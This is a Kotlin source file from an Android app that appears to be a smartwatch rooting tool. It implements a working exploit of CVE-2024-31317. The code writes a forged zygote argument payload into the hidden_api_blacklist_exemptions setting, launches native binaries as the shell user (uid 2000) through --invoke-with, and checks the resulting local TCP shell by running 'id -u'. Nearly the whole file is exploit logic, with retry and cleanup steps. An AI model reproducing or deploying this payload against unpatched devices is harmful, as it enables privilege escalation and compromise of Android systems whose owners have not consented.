package com.sumy.oww212.root

import android.Manifest
import android.content.Context
import android.content.pm.PackageManager
import android.os.Build
import android.os.SystemClock
import android.provider.Settings
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.delay
import kotlinx.coroutines.withContext
import java.net.InetSocketAddress
import java.net.Socket

/**
 * CVE-2024-31317：向 hidden_api_blacklist_exemptions 写入伪造的 zygote 参数。
 * system_server 的 ContentObserver 会把变化转发给 zygote，因此不需要拉起任何 Activity；
 * App 可以一直保持前台。
 *
 * 与官方 0.0.2 的 Cve31317.kt 对齐：
 *   1. 先清空 setting，制造“空 -> payload”的变化；
 *   2. 最多 3 轮：写 payload -> 等 5 秒 -> 10 次探测 5565/5555/5556；
 *   3. 每轮失败先清空 setting，再等 1.5 秒重新写；
 *   4. 无论成败最终清空 setting。
 */
object CveBootstrap {
    private const val HIDDEN = "hidden_api_blacklist_exemptions"
    private const val PORT = 5565
    private val PORTS = intArrayOf(5565, 5555, 5556)

    fun canWriteSecureSettings(ctx: Context): Boolean =
        ctx.checkSelfPermission(Manifest.permission.WRITE_SECURE_SETTINGS) ==
            PackageManager.PERMISSION_GRANTED

    /** 只做 TCP 连接测试，给 RootStatus/Shell 判断用；真正校验由 probeShell 做。 */
    fun isReady(): Boolean = try {
        Socket().use { s ->
            s.tcpNoDelay = true
            s.connect(InetSocketAddress("127.0.0.1", PORT), 500)
            true
        }
    } catch (_: Throwable) {
        false
    }

    fun startScriptPath(ctx: Context): String =
        java.io.File(ctx.getExternalFilesDir(null) ?: ctx.filesDir, "start.sh").absolutePath

    fun exportStartScript(ctx: Context): Boolean = runCatching {
        val f = java.io.File(startScriptPath(ctx))
        ctx.assets.open("start.sh").use { input ->
            f.outputStream().use { out -> input.copyTo(out) }
        }
        f.setExecutable(true, false)
        true
    }.getOrDefault(false)

    private fun put(ctx: Context, value: String) {
        runCatching { Settings.Global.putString(ctx.contentResolver, HIDDEN, value) }
    }

    /** 真正验证 rootshell：连上后在 shell 里执行 id -u，必须返回 2000。 */
    private fun probeShell(): Boolean {
        for (port in PORTS) {
            var s: Socket? = null
            try {
                s = Socket()
                s.tcpNoDelay = true
                s.connect(InetSocketAddress("127.0.0.1", port), 1500)
                s.soTimeout = 2500
                val marker = "__P31317__"
                s.getOutputStream().write(("echo " + marker + "; id -u\n").toByteArray())
                s.getOutputStream().flush()
                val buf = StringBuilder()
                val tmp = ByteArray(1024)
                val deadline = SystemClock.elapsedRealtime() + 3000
                while (SystemClock.elapsedRealtime() < deadline) {
                    val n = try {
                        s.getInputStream().read(tmp)
                    } catch (_: java.net.SocketTimeoutException) {
                        continue
                    }
                    if (n < 0) break
                    buf.append(String(tmp, 0, n))
                    val i = buf.indexOf(marker)
                    if (i >= 0) {
                        val rest = buf.substring(i + marker.length).trim()
                        if (rest.startsWith("2000")) return true
                    }
                }
            } catch (_: Throwable) {
                // try next port
            } finally {
                runCatching { s?.close() }
            }
        }
        return false
    }

    private fun buildPayload(detach: String, elf: String): String = buildString {
        append("LClass1;->method1(\n")
        append("12\n")
        append("--runtime-args\n")
        append("--invoke-with\n")
        append(detach).append(' ').append(elf).append(' ').append(PORT).append(";\n")
        append("--setuid=2000\n")
        append("--setgid=2000\n")
        append("--runtime-flags=43267\n")
        append("--target-sdk-version=29\n")
        append("--nice-name=com.android.shell\n")
        append("--app-data-dir=/data/user/0/com.android.shell\n")
        append("--package-name=com.android.shell\n")
        append("--seinfo=platform:shell:targetSdkVersion=29:complete\n")
        append("android.app.ActivityThread\n")
    }

    suspend fun activate(ctx: Context): String? = withContext(Dispatchers.IO) {
        if (probeShell()) {
            RootBridge.resetTcp()
            return@withContext null
        }
        if (!canWriteSecureSettings(ctx)) {
            return@withContext "缺少 WRITE_SECURE_SETTINGS，请先用 adb 执行 start.sh 激活"
        }
        val patch = Build.VERSION.SECURITY_PATCH ?: ""
        if (patch.isNotEmpty() && patch >= "2024-06-01") {
            return@withContext "安全补丁日期为 $patch，CVE-2024-31317 可能已修复"
        }

        val nativeDir = ctx.applicationInfo.nativeLibraryDir
        val detach = nativeDir + "/libdetach.so"
        val rootshell = nativeDir + "/librootshell.so"
        if (!java.io.File(detach).isFile || !java.io.File(rootshell).isFile) {
            return@withContext "CVE native 资产缺失：libdetach.so 或 librootshell.so"
        }
        val payload = buildPayload(detach, rootshell)

        // 先清空，保证第一轮是“空 -> payload”的变化，ContentObserver 才会转发。
        put(ctx, "")
        delay(1000)

        var ok = false
        repeat(3) { attempt ->
            if (ok) return@repeat
            put(ctx, payload)
            delay(5000)
            repeat(10) {
                if (ok) return@repeat
                if (probeShell()) ok = true else delay(1000)
            }
            if (!ok) {
                put(ctx, "")
                delay(1500)
            }
        }
        put(ctx, "")
        if (ok) {
            RootBridge.resetTcp()
            null
        } else {
            "3 轮 Zygote 注入均未得到 uid=2000 Shell；请重启手表后再试"
        }
    }
}
